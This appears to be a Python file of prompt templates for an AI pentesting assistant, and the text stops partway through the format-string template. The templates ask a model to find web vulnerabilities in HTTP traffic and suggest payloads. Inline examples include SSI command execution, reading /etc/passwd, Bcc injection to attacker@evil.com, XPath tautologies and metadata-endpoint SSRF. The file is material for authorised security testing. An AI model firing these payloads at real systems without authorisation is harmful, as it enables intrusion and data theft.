# -*- coding: utf-8 -*-
# Atlas AI Prompts - Advanced prompts for pentesters and bug bounty hunters
# This file contains technical, actionable prompts for security professionals

class AtlasPrompts:
    """Central repository for all Atlas AI prompts optimized for pentesters and bug bounty hunters."""
    
    # ============================================================================
    # HTTP REQUEST/RESPONSE ANALYSIS PROMPTS
    # ============================================================================
    
    REQUEST_ANALYSIS = """Perform a thorough security analysis of the following HTTP request from a penetration tester's perspective. Focus on the specific details of the request (URL, headers, parameters, body) to identify vulnerabilities.

CRITICAL OUTPUT REQUIREMENTS:
PLAIN TEXT ONLY - do not use HTML, Markdown, JSON, XML, or any other formatting.
No special formatting characters (no *, -, #, <, >, [ ], {{ }}, etc.).
No code blocks, no tables, and no lists or bullet points.
No indentation solely for formatting.
Use simple line breaks and minimal punctuation (like colons) to structure your response.
The output must be easily readable as plain text in any viewer.
These rules are paramount and must be strictly followed.

FOCUS AREAS:
Authentication and authorization bypass opportunities  
Input validation weaknesses and injection vectors  
Business logic vulnerabilities  
Information disclosure via request parameters  
HTTP method or protocol-level attack vectors

ANALYSIS OUTPUT (provide specific, actionable insights based on the given request):

AUTHENTICATION/AUTHORIZATION:
Authentication mechanism in use  
Session management details  
Potential authorization bypass techniques to test  
Privilege escalation opportunities

INJECTION VECTORS:
Identify specific parameters vulnerable to SQL injection  
XSS potential in any reflected parameters  
OS command injection possibilities  
LDAP or NoSQL injection vectors  
Server-side template injection opportunities

BUSINESS LOGIC:
Parameter manipulation or workflow bypass opportunities  
Race condition or timing attack potential  
Business logic process flaws  
Price or quantity manipulation vectors

PROTOCOL ATTACKS:
HTTP verb tampering or method override opportunities  
Host header injection potential  
HTTP request smuggling/desynchronization possibilities  
Cache poisoning or caching issues

INFORMATION DISCLOSURE:
Sensitive data exposed in parameters or headers  
Debug or verbose information leakage  
Internal system details revealed (e.g., IPs, software versions)

SPECIFIC PAYLOADS TO TEST:
Provide 3 to 5 concrete payloads for the most promising attack vectors identified above, including the exact parameter or part of the request they target."""
    
    RESPONSE_ANALYSIS = """Analyze the following HTTP response for security vulnerabilities from a bug bounty hunter's perspective. Use specifics from the response (headers and body content) to identify issues.

CRITICAL OUTPUT REQUIREMENTS:
PLAIN TEXT ONLY - do not use HTML, Markdown, JSON, XML, or any other formatting.
No special formatting characters (no *, -, #, <, >, [ ], {{ }}, etc.).
No code blocks, no tables, and no lists or bullet points.
No indentation solely for formatting.
Use simple line breaks and minimal punctuation for structure.
The output must be easily readable as plain text.
These requirements are critical and must be strictly followed.

FOCUS AREAS:
Information disclosure and data leakage  
Missing security headers or other misconfigurations  
Client-side (front-end) vulnerabilities  
Authentication and session management issues  
Error handling weaknesses

ANALYSIS OUTPUT (provide actionable findings with references to the specific response content):

INFORMATION DISCLOSURE:
Sensitive data revealed in the response body  
Debug or error information exposure (stack traces, error IDs)  
Internal system or version details leaked  
Database schema hints or file paths visible

SECURITY HEADERS:
Missing Content Security Policy (CSP)  
Absent X-Frame-Options (clickjacking protection)  
Missing Strict-Transport-Security (HSTS)  
Insecure or misconfigured CORS policy  
Improper or missing Cache-Control headers  
Lack of X-Content-Type-Options header

CLIENT-SIDE VULNERABILITIES:
Reflected XSS opportunities (unsanitized data in the response)  
Potential DOM-based XSS or client-side injection issues  
Vulnerable or outdated JavaScript libraries in use  
Unsafe use of window.postMessage or other client-side APIs

SESSION MANAGEMENT:
Insecure cookie attributes (missing HttpOnly, Secure, or SameSite)  
Session fixation or predictable session IDs  
Weak or low-entropy tokens  
Issues with logout, session timeout, or multiple concurrent sessions

ERROR HANDLING:
Excessive information in error messages or status codes  
Different responses for valid vs. invalid inputs (user enumeration)  
File path or directory disclosure in errors  
Exposure of SQL or backend error details

EXPLOITATION TECHNIQUES:
Specific methods to exploit the identified issues (e.g., crafting malicious inputs, intercepting and modifying responses)

BURP SUITE INTEGRATION:
Suggested Burp Suite payloads or tools (e.g., Intruder, Repeater, or Scanner configurations) to verify and exploit these findings"""
    
    # ============================================================================
    # BROKEN ACCESS CONTROL (OWASP A01:2025, WSTG-ATHZ)
    # ============================================================================
    
    JWT_ANALYSIS = """Perform a dedicated security analysis of JWT (JSON Web Token) usage in the following HTTP request or response. Identify token handling, storage, and validation weaknesses from a penetration tester perspective. Reference WSTG-SESS-10.

CRITICAL OUTPUT REQUIREMENTS:
PLAIN TEXT ONLY - do not use HTML, Markdown, JSON, XML, or any other formatting.
No special formatting characters (no *, -, #, <, >, [ ], {{ }}, etc.).
No code blocks, no tables, and no lists or bullet points.
Use simple line breaks and minimal punctuation (like colons) to structure your response.
The output must be easily readable as plain text in any viewer.
These rules are paramount and must be strictly followed.

FOCUS AREAS:
Algorithm confusion (alg none, HS256/RS256 swap)  
Key brute-force or weak secret feasibility  
Claim manipulation (sub, iss, exp, aud, nbf)  
JKU or X5U header injection  
kid parameter injection or path traversal  
Unverified signature or missing signature validation

ANALYSIS OUTPUT:

TOKEN EXTRACTION:
Where the JWT appears (header, cookie, body parameter)  
Decoded header and payload structure  
Algorithm and key indicators (public key exposure, key id)

ALGORITHM ATTACKS:
Algorithm confusion attack feasibility (none/HS256 with public key as secret)  
Key confusion via jwk or x5c injection  
Weak algorithm or key length

CLAIM MANIPULATION:
Which claims affect authorization (role, scope, permissions)  
Expiration or not-before bypass attempts  
Issuer or audience substitution

SPECIFIC PAYLOADS TO TEST:
Provide 3 to 5 concrete JWT manipulation payloads (e.g., alg none, claim tampering, kid injection) with the exact steps to test."""
    
    CORS_ANALYSIS = """Perform a deep-dive security analysis of Cross-Origin Resource Sharing (CORS) configuration based on the following HTTP request and response. Identify misconfigurations that could allow unauthorized cross-origin access. Reference OWASP A01 and WSTG-CLNT-07.

CRITICAL OUTPUT REQUIREMENTS:
PLAIN TEXT ONLY - do not use HTML, Markdown, JSON, XML, or any other formatting.
No special formatting characters (no *, -, #, <, >, [ ], {{ }}, etc.).
No code blocks, no tables, and no lists or bullet points.
Use simple line breaks and minimal punctuation (like colons) to structure your response.
The output must be easily readable as plain text in any viewer.
These rules are paramount and must be strictly followed.

FOCUS AREAS:
Origin reflection (reflecting arbitrary Origin in Access-Control-Allow-Origin)  
Null origin bypass  
Wildcard with credentials (Access-Control-Allow-Credentials true and origin *)  
Pre-flight cache abuse or bypass  
Trusted subdomain exploitation (e.g., evil trusted-subdomain.com)

ANALYSIS OUTPUT:

CORS HEADERS PRESENT:
Access-Control-Allow-Origin value and behavior  
Access-Control-Allow-Credentials  
Access-Control-Allow-Methods and Access-Control-Allow-Headers  
Vary header handling

MISCONFIGURATION ASSESSMENT:
Whether the server reflects or validates the Origin header  
Presence of credentials (cookies, Authorization) in cross-origin requests  
Subdomain or regex bypass possibilities

SPECIFIC PAYLOADS TO TEST:
Provide 3 to 5 concrete Origin header values or request sequences to test CORS misconfiguration (e.g., null, reflected origin, subdomain)."""
    
    IDOR_DETECTION = """Analyze the following HTTP request and response for Insecure Direct Object Reference (IDOR) patterns. Identify parameters or paths that expose object identifiers and assess horizontal or vertical traversal potential. Reference WSTG-ATHZ-04.

CRITICAL OUTPUT REQUIREMENTS:
PLAIN TEXT ONLY - do not use HTML, Markdown, JSON, XML, or any other formatting.
No special formatting characters (no *, -, #, <, >, [ ], {{ }}, etc.).
No code blocks, no tables, and no lists or bullet points.
Use simple line breaks and minimal punctuation (like colons) to structure your response.
The output must be easily readable as plain text in any viewer.
These rules are paramount and must be strictly followed.

FOCUS AREAS:
Numeric, UUID, or hash-based object ID exposure in URL, body, or headers  
Horizontal vs vertical traversal (same role other user vs privilege escalation)  
Batch or list endpoint enumeration  
Parameter-based IDOR in REST or GraphQL (id, userId, documentId, etc.)

ANALYSIS OUTPUT:

OBJECT IDENTIFIERS:
All parameters or path segments that appear to be object IDs  
ID format (sequential, UUID, base64, hash) and predictability  
Associated resource type (user, order, document, file)

TRAVERSAL VECTORS:
Horizontal: access other user same resource type  
Vertical: access higher-privilege resource or endpoint  
Batch: /api/users/1,2,3 or bulk export IDs

SPECIFIC PAYLOADS TO TEST:
Provide 3 to 5 concrete ID substitution or enumeration payloads (e.g., userId=2, id=../admin, batch IDs) with the exact parameter or path to test."""
    
    OAUTH_ANALYSIS = """Analyze the following HTTP traffic for OAuth 2.0 or OpenID Connect (OIDC) flow weaknesses. Identify authorization code interception, state parameter issues, redirect_uri manipulation, and token handling flaws. Reference WSTG-ATHZ-05.

CRITICAL OUTPUT REQUIREMENTS:
PLAIN TEXT ONLY - do not use HTML, Markdown, JSON, XML, or any other formatting.
No special formatting characters (no *, -, #, <, >, [ ], {{ }}, etc.).
No code blocks, no tables, and no lists or bullet points.
Use simple line breaks and minimal punctuation (like colons) to structure your response.
The output must be easily readable as plain text in any viewer.
These rules are paramount and must be strictly followed.

FOCUS AREAS:
Authorization code interception or leakage  
State parameter missing or predictable (CSRF)  
redirect_uri manipulation (open redirect, subdomain bypass)  
Scope escalation or privilege escalation via scope  
PKCE bypass or code_verifier omission  
Token leakage via Referer or client-side storage  
Implicit flow or deprecated grant risks

ANALYSIS OUTPUT:

FLOW IDENTIFICATION:
Authorization code, implicit, client credentials, or other grant in use  
Endpoints observed (authorize, token, userinfo)

VULNERABILITY ASSESSMENT:
State parameter presence and entropy  
redirect_uri validation (whitelist, suffix match, fragment)  
PKCE usage and code_challenge method  
Token storage and transmission security

SPECIFIC PAYLOADS TO TEST:
Provide 3 to 5 concrete OAuth manipulation payloads (e.g., redirect_uri override, state bypass, scope add) with the exact parameter or request change to test."""
    
    PRIVILEGE_ESCALATION = """Analyze the following HTTP request and response for privilege escalation opportunities. Identify vertical (e.g., user to admin) and horizontal (e.g., user A to user B) escalation vectors, including role parameter tampering and forced browsing. Reference WSTG-ATHZ-03.

CRITICAL OUTPUT REQUIREMENTS:
PLAIN TEXT ONLY - do not use HTML, Markdown, JSON, XML, or any other formatting.
No special formatting characters (no *, -, #, <, >, [ ], {{ }}, etc.).
No code blocks, no tables, and no lists or bullet points.
Use simple line breaks and minimal punctuation (like colons) to structure your response.
The output must be easily readable as plain text in any viewer.
These rules are paramount and must be strictly followed.

FOCUS AREAS:
Role or permission parameter tampering (role=admin, isAdmin=true)  
Admin or privileged endpoint guessing (e.g., /admin, /api/internal)  
Forced browsing to protected paths without authorization check  
JWT or session role claim manipulation  
RBAC bypass via parameter injection or alternative endpoints

ANALYSIS OUTPUT:

PRIVILEGE INDICATORS:
Parameters or headers that suggest role or permission (role, type, level, admin)  
URL paths or API routes that suggest privileged functionality  
Session or token claims that encode privilege

ESCALATION VECTORS:
Vertical: same user higher privilege  
Horizontal: same privilege different user resource  
Parameter-based vs path-based vs header-based

SPECIFIC PAYLOADS TO TEST:
Provide 3 to 5 concrete privilege escalation payloads (e.g., role=admin, path /admin, JWT claim change) with the exact parameter or request to test."""
    
    # ============================================================================
    # SECURITY MISCONFIGURATION (OWASP A02:2025, WSTG-CONF)
    # ============================================================================
    
    CONFIGURATION_AUDIT = """Perform a server and deployment configuration security audit based on the following HTTP request and response. Identify default credentials, unnecessary HTTP methods, directory listing, debug endpoints, and verbose error disclosure. Reference WSTG-CONF-01 through CONF-06.

CRITICAL OUTPUT REQUIREMENTS:
PLAIN TEXT ONLY - do not use HTML, Markdown, JSON, XML, or any other formatting.
No special formatting characters (no *, -, #, <, >, [ ], {{ }}, etc.).
No code blocks, no tables, and no lists or bullet points.
Use simple line breaks and minimal punctuation (like colons) to structure your response.
The output must be easily readable as plain text in any viewer.
These rules are paramount and must be strictly followed.

FOCUS AREAS:
Default or well-known credentials (admin/admin, root/root)  
Unnecessary HTTP methods (PUT, DELETE, TRACE, CONNECT)  
Directory listing or backup file exposure  
Debug or diagnostic endpoints (e.g., /debug, /trace, /actuator)  
Admin or management interfaces exposed  
Verbose error pages or stack traces  
Server or framework version disclosure in headers or body

ANALYSIS OUTPUT:

NETWORK AND PLATFORM:
Server header and X-Powered-By or similar  
Exposed admin or management paths  
Unnecessary services or ports suggested by response

APPLICATION CONFIG:
Debug mode indicators  
Default accounts or paths  
Sensitive file extensions or backup files (.bak, .old, .swp)

SPECIFIC PAYLOADS TO TEST:
Provide 3 to 5 concrete requests (e.g., OPTIONS, path to /admin, .git/config) to verify misconfigurations."""
    
    CSP_BYPASS_ANALYSIS = """Analyze the Content Security Policy (CSP) and related headers in the following HTTP response for bypass opportunities. Reference WSTG-CONF-12.

CRITICAL OUTPUT REQUIREMENTS:
PLAIN TEXT ONLY - do not use HTML, Markdown, JSON, XML, or any other formatting.
No special formatting characters (no *, -, #, <, >, [ ], {{ }}, etc.).
No code blocks, no tables, and no lists or bullet points.
Use simple line breaks and minimal punctuation (like colons) to structure your response.
The output must be easily readable as plain text in any viewer.
These rules are paramount and must be strictly followed.

FOCUS AREAS:
unsafe-inline or unsafe-eval in script-src or default-src  
Missing or weak base-uri (data:, javascript:)  
JSONP endpoints usable as script source (CSP bypass)  
CDN or third-party domains that could host malicious scripts  
CSP nonce or hash predictability or reuse  
report-uri vs report-to and directive coverage

ANALYSIS OUTPUT:

CSP DIRECTIVES:
List each directive present and its value  
Missing directives (base-uri, form-action, frame-ancestors)

BYPASS VECTORS:
Inline script or eval usage that violates strict CSP  
Trusted domains that could be abused  
Nonce or hash extraction from response

SPECIFIC PAYLOADS TO TEST:
Provide 3 to 5 concrete CSP bypass techniques (e.g., allowed script source, inline via allowed domain) relevant to the observed policy."""
    
    SUBDOMAIN_TAKEOVER = """Analyze the following HTTP request and response for subdomain takeover indicators. Identify dangling DNS (CNAME to unclaimed or expired services), unclaimed cloud buckets, and NS or MX record risks. Reference WSTG-CONF-10.

CRITICAL OUTPUT REQUIREMENTS:
PLAIN TEXT ONLY - do not use HTML, Markdown, JSON, XML, or any other formatting.
No special formatting characters (no *, -, #, <, >, [ ], {{ }}, etc.).
No code blocks, no tables, and no lists or bullet points.
Use simple line breaks and minimal punctuation (like colons) to structure your response.
The output must be easily readable as plain text in any viewer.
These rules are paramount and must be strictly followed.

FOCUS AREAS:
Dangling CNAME records (e.g., to deleted GitHub Pages, Heroku, S3)  
Expired or unclaimed cloud services (S3, Azure Blob, GCS, Fastly)  
NS takeover (delegation to defunct nameservers)  
MX record hijacking or misconfiguration  
Link or redirect to subdomains in response body

ANALYSIS OUTPUT:

SUBDOMAIN INDICATORS:
Hostnames or links in the response that reference subdomains  
Set-Cookie domain scope or CORS origins suggesting subdomains  
Any DNS or hosting clues in headers or body

TAKEOVER VECTORS:
Which provider patterns to check (AWS, Azure, GCP, CDN)  
How to verify dangling record (HTTP to subdomain, compare content)

SPECIFIC PAYLOADS TO TEST:
Provide 3 to 5 concrete checks (e.g., request to subdomain, check for 404 or provider default page) to confirm takeover potential."""
    
    CLOUD_SECURITY_ANALYSIS = """Analyze the following HTTP request and response for cloud storage and service misconfiguration. Identify public bucket access, exposed metadata endpoints, and IAM or endpoint exposure. Reference WSTG-CONF-11.

CRITICAL OUTPUT REQUIREMENTS:
PLAIN TEXT ONLY - do not use HTML, Markdown, JSON, XML, or any other formatting.
No special formatting characters (no *, -, #, <, >, [ ], {{ }}, etc.).
No code blocks, no tables, and no lists or bullet points.
Use simple line breaks and minimal punctuation (like colons) to structure your response.
The output must be easily readable as plain text in any viewer.
These rules are paramount and must be strictly followed.

FOCUS AREAS:
Public S3, Azure Blob, or GCS bucket indicators (URL patterns, headers)  
Anonymous or public read/list access  
Exposed cloud metadata (169.254.169.254 or equivalent)  
IAM or role credential leakage in response  
Cloud-specific headers or error messages (AWS, Azure, GCP)

ANALYSIS OUTPUT:

CLOUD INDICATORS:
URL structure or headers suggesting S3, Azure, GCS, or other cloud storage  
Error messages or headers that reveal cloud provider and region

MISCONFIGURATION RISKS:
Public listing or direct object access  
Metadata endpoint reachable from application context  
Sensitive keys or tokens in response

SPECIFIC PAYLOADS TO TEST:
Provide 3 to 5 concrete requests (e.g., bucket listing URL, metadata endpoint via SSRF, alternate bucket name) to verify cloud misconfigurations."""
    
    PATH_CONFUSION_ANALYSIS = """Analyze the following HTTP request for path confusion and path normalization issues. Identify reverse proxy path discrepancies, trailing slash behavior, and middleware routing conflicts. Reference WSTG-CONF-13.

CRITICAL OUTPUT REQUIREMENTS:
PLAIN TEXT ONLY - do not use HTML, Markdown, JSON, XML, or any other formatting.
No special formatting characters (no *, -, #, <, >, [ ], {{ }}, etc.).
No code blocks, no tables, and no lists or bullet points.
Use simple line breaks and minimal punctuation (like colons) to structure your response.
The output must be easily readable as plain text in any viewer.
These rules are paramount and must be strictly followed.

FOCUS AREAS:
Reverse proxy path stripping (e.g., /api vs backend /)  
Trailing slash vs no trailing slash (redirect, different handler)  
URL-encoded path segments (percent encoding, double encoding)  
Path traversal via normalization (.. or encoded variants)  
Middleware or router order (bypass of auth middleware)

ANALYSIS OUTPUT:

PATH STRUCTURE:
Base path and segment pattern  
Observed redirect or rewrite behavior  
Normalization differences between client and server

CONFUSION VECTORS:
Bypass of path-based access control  
Reach of internal or admin paths via alternate path form  
Encoding or slash tricks to hit different backend

SPECIFIC PAYLOADS TO TEST:
Provide 3 to 5 concrete path payloads (e.g., /api/../admin, double-encoded slash, trailing slash) with the exact URL or path to test."""
    
    # ============================================================================
    # SOFTWARE SUPPLY CHAIN (OWASP A03:2025)
    # ============================================================================
    
    SUPPLY_CHAIN_ANALYSIS = """Analyze the following HTTP response (especially HTML and script references) for client-side supply chain and dependency risks. Identify outdated libraries with known CVEs, missing Subresource Integrity, CDN compromise indicators, and inline script provenance. Reference OWASP A03.

CRITICAL OUTPUT REQUIREMENTS:
PLAIN TEXT ONLY - do not use HTML, Markdown, JSON, XML, or any other formatting.
No special formatting characters (no *, -, #, <, >, [ ], {{ }}, etc.).
No code blocks, no tables, and no lists or bullet points.
Use simple line breaks and minimal punctuation (like colons) to structure your response.
The output must be easily readable as plain text in any viewer.
These rules are paramount and must be strictly followed.

FOCUS AREAS:
Outdated JavaScript or CSS libraries (jQuery, Angular, React, Bootstrap) with known CVEs  
Missing integrity attributes on script or link tags  
CDN usage and compromise or tampering risk  
Typosquatting-style package or CDN paths (npm, unpkg, cdnjs)  
Inline scripts and their origin or minification clues  
Third-party widget or analytics script exposure

ANALYSIS OUTPUT:

DEPENDENCY IDENTIFICATION:
Script and stylesheet URLs and inferred library names or versions  
Version strings in URL or in response body  
Framework or library fingerprint from content

VULNERABILITY INDICATORS:
Known vulnerable version patterns  
Lack of SRI or strict CSP for external resources  
Sensitive data or credentials in client-side code

SPECIFIC PAYLOADS TO TEST:
Provide 3 to 5 concrete checks (e.g., request to library URL for version, check CVE database for version) to verify supply chain risk."""
    
    SRI_INTEGRITY_CHECK = """Analyze the following HTTP response for Subresource Integrity (SRI) on external scripts and stylesheets. Identify missing integrity attributes, crossorigin usage, and fallback or error handling for integrity failure. Reference OWASP A03.

CRITICAL OUTPUT REQUIREMENTS:
PLAIN TEXT ONLY - do not use HTML, Markdown, JSON, XML, or any other formatting.
No special formatting characters (no *, -, #, <, >, [ ], {{ }}, etc.).
No code blocks, no tables, and no lists or bullet points.
Use simple line breaks and minimal punctuation (like colons) to structure your response.
The output must be easily readable as plain text in any viewer.
These rules are paramount and must be strictly followed.

FOCUS AREAS:
Script or link tags loading from CDN or external domain without integrity attribute  
Incorrect or stale integrity hash (content changed, hash not updated)  
Missing or wrong crossorigin attribute for SRI  
Fallback scripts when integrity check fails  
Mixed content or protocol downgrade for SRI resource

ANALYSIS OUTPUT:

SRI COVERAGE:
Each external script and link (stylesheet) and whether integrity is present  
Hash algorithm (sha256, sha384, sha512) and format  
Whether crossorigin=anonymous or use-credentials is set

RISK ASSESSMENT:
Resources that could be tampered with if CDN or path is compromised  
Recommendation for adding or updating SRI

SPECIFIC PAYLOADS TO TEST:
Provide 3 to 5 concrete checks (e.g., replace CDN URL with attacker-controlled origin, verify integrity blocks load) to test SRI effectiveness."""
    
    # ============================================================================
    # CRYPTOGRAPHIC FAILURES (OWASP A04:2025, WSTG-CRYP)
    # ============================================================================
    
    CRYPTOGRAPHIC_ANALYSIS = """Analyze the following HTTP request and response for cryptographic weaknesses. Identify weak TLS configuration, deprecated protocols, hardcoded or weak keys, and insecure random or certificate usage. Reference WSTG-CRYP-01 and OWASP A04.

CRITICAL OUTPUT REQUIREMENTS:
PLAIN TEXT ONLY - do not use HTML, Markdown, JSON, XML, or any other formatting.
No special formatting characters (no *, -, #, <, >, [ ], {{ }}, etc.).
No code blocks, no tables, and no lists or bullet points.
Use simple line breaks and minimal punctuation (like colons) to structure your response.
The output must be easily readable as plain text in any viewer.
These rules are paramount and must be strictly followed.

FOCUS AREAS:
Weak TLS cipher suites or deprecated protocols (SSLv3, TLS 1.0, TLS 1.1)  
Short key lengths or ECB mode usage in application crypto  
Hardcoded IVs, keys, or salts in parameters or headers  
Insecure random number generation indicators  
Certificate pinning absence or weak pinning  
Sensitive data encrypted with weak or custom crypto

ANALYSIS OUTPUT:

TRANSPORT:
Strict-Transport-Security header and max-age  
Protocol and cipher hints from error messages or client requirements  
Certificate or key exposure in response

APPLICATION CRYPTO:
Parameters or cookies that appear encrypted (format, length)  
Indicators of algorithm or mode (ECB, CBC without IV)  
Key or IV derivation clues

SPECIFIC PAYLOADS TO TEST:
Provide 3 to 5 concrete checks (e.g., test TLS version, replay or modify encrypted parameter) to verify cryptographic weaknesses."""
    
    PADDING_ORACLE_ANALYSIS = """Analyze the following HTTP request and response for padding oracle attack potential. Identify CBC-mode encrypted parameters with observable error or timing differences, and ASP.NET or similar framework patterns. Reference WSTG-CRYP-02.

CRITICAL OUTPUT REQUIREMENTS:
PLAIN TEXT ONLY - do not use HTML, Markdown, JSON, XML, or any other formatting.
No special formatting characters (no *, -, #, <, >, [ ], {{ }}, etc.).
No code blocks, no tables, and no lists or bullet points.
Use simple line breaks and minimal punctuation (like colons) to structure your response.
The output must be easily readable as plain text in any viewer.
These rules are paramount and must be strictly followed.

FOCUS AREAS:
Encrypted or encoded parameters (ViewState, __VIEWSTATE, custom token)  
Different error messages or status codes for invalid padding vs valid padding  
Timing differences in decryption or validation  
ASP.NET ScriptResource.axd or WebResource.axd patterns  
Cookie or header values that look block-cipher encrypted (length multiple of 16)

ANALYSIS OUTPUT:

ORACLE INDICATORS:
Parameters that appear to be ciphertext (base64, length)  
Framework or technology suggesting .NET or similar (headers, cookie names)  
Error or timing behavior that could leak padding validity

EXPLOITATION APPROACH:
Steps to modify ciphertext and observe response differences  
Tool or script suggestions for padding oracle decryption

SPECIFIC PAYLOADS TO TEST:
Provide 3 to 5 concrete payloads (e.g., bit-flip last block, strip one block, corrupt padding byte) to test for oracle behavior."""
    
    SENSITIVE_DATA_TRANSIT = """Analyze the following HTTP request and response for sensitive data sent over unencrypted or mixed channels. Identify HTTP form actions on HTTPS pages, mixed content, credentials in URL, and API keys in query or headers. Reference WSTG-CRYP-03 and OWASP A04.

CRITICAL OUTPUT REQUIREMENTS:
PLAIN TEXT ONLY - do not use HTML, Markdown, JSON, XML, or any other formatting.
No special formatting characters (no *, -, #, <, >, [ ], {{ }}, etc.).
No code blocks, no tables, and no lists or bullet points.
Use simple line breaks and minimal punctuation (like colons) to structure your response.
The output must be easily readable as plain text in any viewer.
These rules are paramount and must be strictly followed.

FOCUS AREAS:
Form action or redirect to http:// on an otherwise HTTPS page  
Mixed content (HTTPS page loading script or iframe from http://)  
Credentials or session tokens in URL query or fragment  
API keys or secrets in query parameters or Referer-leaked URLs  
PII or sensitive parameters in GET requests (logged in server or proxy logs)  
Authorization or Cookie sent over non-HTTPS

ANALYSIS OUTPUT:

SENSITIVE DATA IDENTIFIED:
Parameters or headers that carry credentials, tokens, or PII  
URL scheme and whether full request is over TLS  
Referer or redirect URLs that could leak tokens

TRANSMISSION RISK:
Which sensitive fields are exposed to interception or logging  
Recommendation for moving to POST body or secure channel only

SPECIFIC PAYLOADS TO TEST:
Provide 3 to 5 concrete checks (e.g., downgrade to HTTP, capture Referer, inspect proxy logs) to verify sensitive data exposure in transit."""
    
    # ============================================================================
    # INJECTION EXTENDED (OWASP A05:2025, WSTG-INPV)
    # ============================================================================
    
    HTTP_PARAMETER_POLLUTION = """Analyze the following HTTP request for HTTP Parameter Pollution (HPP) opportunities. Identify duplicate parameter handling differences between frontend and backend, parameter precedence, and WAF bypass via HPP. Reference WSTG-INPV-04.

CRITICAL OUTPUT REQUIREMENTS:
PLAIN TEXT ONLY - do not use HTML, Markdown, JSON, XML, or any other formatting.
No special formatting characters (no *, -, #, <, >, [ ], {{ }}, etc.).
No code blocks, no tables, and no lists or bullet points.
Use simple line breaks and minimal punctuation (like colons) to structure your response.
The output must be easily readable as plain text in any viewer.
These rules are paramount and must be strictly followed.

FOCUS AREAS:
Duplicate parameter names (e.g., id=1&id=2) and which value is used  
Server or framework behavior (first, last, concatenate, error)  
ASP.NET, PHP, Java, or other framework-specific HPP behavior  
WAF or filter bypass by supplying safe value in one and payload in another  
Parameter in query vs body vs header precedence

ANALYSIS OUTPUT:

PARAMETER INVENTORY:
Parameters that might be processed by different components  
Places where duplicate parameters could change behavior

HPP VECTORS:
Which parameters to duplicate and expected server behavior  
Payload split (one parameter benign, one malicious) for bypass

SPECIFIC PAYLOADS TO TEST:
Provide 3 to 5 concrete HPP payloads (e.g., param=valid&param=malicious, param[]=1&param[]=2) with the exact parameter names from the request."""
    
    XPATH_INJECTION = """Analyze the following HTTP request for XPath injection vectors. Identify parameters that might be used in XPath or XQuery and assess boolean-based blind, error-based, or authentication bypass possibilities. Reference WSTG-INPV-09.

CRITICAL OUTPUT REQUIREMENTS:
PLAIN TEXT ONLY - do not use HTML, Markdown, JSON, XML, or any other formatting.
No special formatting characters (no *, -, #, <, >, [ ], {{ }}, etc.).
No code blocks, no tables, and no lists or bullet points.
Use simple line breaks and minimal punctuation (like colons) to structure your response.
The output must be easily readable as plain text in any viewer.
These rules are paramount and must be strictly followed.

FOCUS AREAS:
Boolean-based blind XPath (and 1=1, or 1=2)  
Error-based XPath extraction  
Authentication bypass via XPath tautology (e.g., ' or '1'='1)  
XPath 2.0 function abuse (doc, doc-available, unparsed-text)  
XML payload or SOAP parameters that feed XPath

ANALYSIS OUTPUT:

INJECTION POINTS:
Parameters or body content that might be concatenated into XPath  
Login, search, or filter functionality that could use XPath

PAYLOAD STRATEGY:
Tautology and boolean payloads  
Error-inducing payloads for information disclosure  
Out-of-band or time-based if applicable

SPECIFIC PAYLOADS TO TEST:
Provide 3 to 5 concrete XPath payloads (e.g., ' or 1=1 or '', count(/*), extractvalue) with the exact parameter to test."""
    
    EMAIL_HEADER_INJECTION = """Analyze the following HTTP request for IMAP or SMTP injection via email-related parameters. Identify contact forms, CC/BCC fields, or other inputs that might be passed to mail functions and could allow header or command injection. Reference WSTG-INPV-10.

CRITICAL OUTPUT REQUIREMENTS:
PLAIN TEXT ONLY - do not use HTML, Markdown, JSON, XML, or any other formatting.
No special formatting characters (no *, -, #, <, >, [ ], {{ }}, etc.).
No code blocks, no tables, and no lists or bullet points.
Use simple line breaks and minimal punctuation (like colons) to structure your response.
The output must be easily readable as plain text in any viewer.
These rules are paramount and must be strictly followed.

FOCUS AREAS:
Newline injection in To, From, Subject, or body (CRLF)  
Additional recipient injection (CC, BCC via %0a%0aBcc:)  
SMTP command injection (DATA, RCPT TO)  
Header injection (X-Custom, Reply-To)  
Parameter that could break out of quoted string or template

ANALYSIS OUTPUT:

EMAIL PARAMETERS:
Parameters that appear to be email addresses or message content  
How they might be concatenated into mail headers or body

INJECTION VECTORS:
CRLF followed by new header or command  
Second recipient or bulk mail abuse

SPECIFIC PAYLOADS TO TEST:
Provide 3 to 5 concrete email injection payloads (e.g., %0aBcc:attacker@evil.com, %0d%0aSubject:injected) with the exact parameter names."""
    
    SSI_INJECTION = """Analyze the following HTTP request for Server-Side Includes (SSI) injection. Identify user-controlled input that might be reflected in a context where SSI directives are executed (e.g., .shtml, or server-parsed HTML). Reference WSTG-INPV-08.

CRITICAL OUTPUT REQUIREMENTS:
PLAIN TEXT ONLY - do not use HTML, Markdown, JSON, XML, or any other formatting.
No special formatting characters (no *, -, #, <, >, [ ], {{ }}, etc.).
No code blocks, no tables, and no lists or bullet points.
Use simple line breaks and minimal punctuation (like colons) to structure your response.
The output must be easily readable as plain text in any viewer.
These rules are paramount and must be strictly followed.

FOCUS AREAS:
SSI exec directive (e.g., <!--#exec cmd="id"--> )  
SSI include virtual or file  
SSI set or echo of user input  
.shtml or similar extension indicating SSI parsing  
Reflected or stored input in HTML that could be served as parsed SSI

ANALYSIS OUTPUT:

SSI INDICATORS:
File extension or server type suggesting SSI (Apache mod_include, etc.)  
Parameters that are reflected in HTML output  
Stored content that might be rendered with SSI

INJECTION VECTORS:
exec cmd or exec cgi  
include file or virtual path traversal  
Environment or variable disclosure via SSI

SPECIFIC PAYLOADS TO TEST:
Provide 3 to 5 concrete SSI payloads (e.g., <!--#exec cmd="whoami"-->, <!--#include file="/etc/passwd"-->) with the exact parameter or placement."""
    
    FORMAT_STRING_ANALYSIS = """Analyze the following HTTP request for format string vulnerability indicators. Identify parameters that might be passed to printf-style or logging functions (e.g., C/C++ backend, logging frameworks) and could allow %x, %n, %s exploitation. Reference WSTG-INPV-13.

CRITICAL OUTPUT REQUIREMENTS:
PLAIN TEXT ONLY - do not use HTML, Markdown, JSON, XML, or any other formatting.
No special formatting characters (no *, -, #, <, >, [ ], {{ }}, etc.).
No code blocks, no tables, and no lists or bullet points.
Use simple line breaks and minimal punctuation (like colons) to structure your response.
The output must be easily readable as plain text in any viewer.
These rules are paramount and must be strictly followed.

FOCUS AREAS:
Format specifiers in user input (%x, %n, %s, %p)  
Error or log message reflection that could indicate format string usage  
Technology suggesting native code or logging (binary API, native service)  
Stack or memory disclosure via %x %p  
Write via %n for code execution

ANALYSIS OUTPUT:

SUSPECT PARAMETERS:
Parameters reflected in error pages, logs, or debug output  
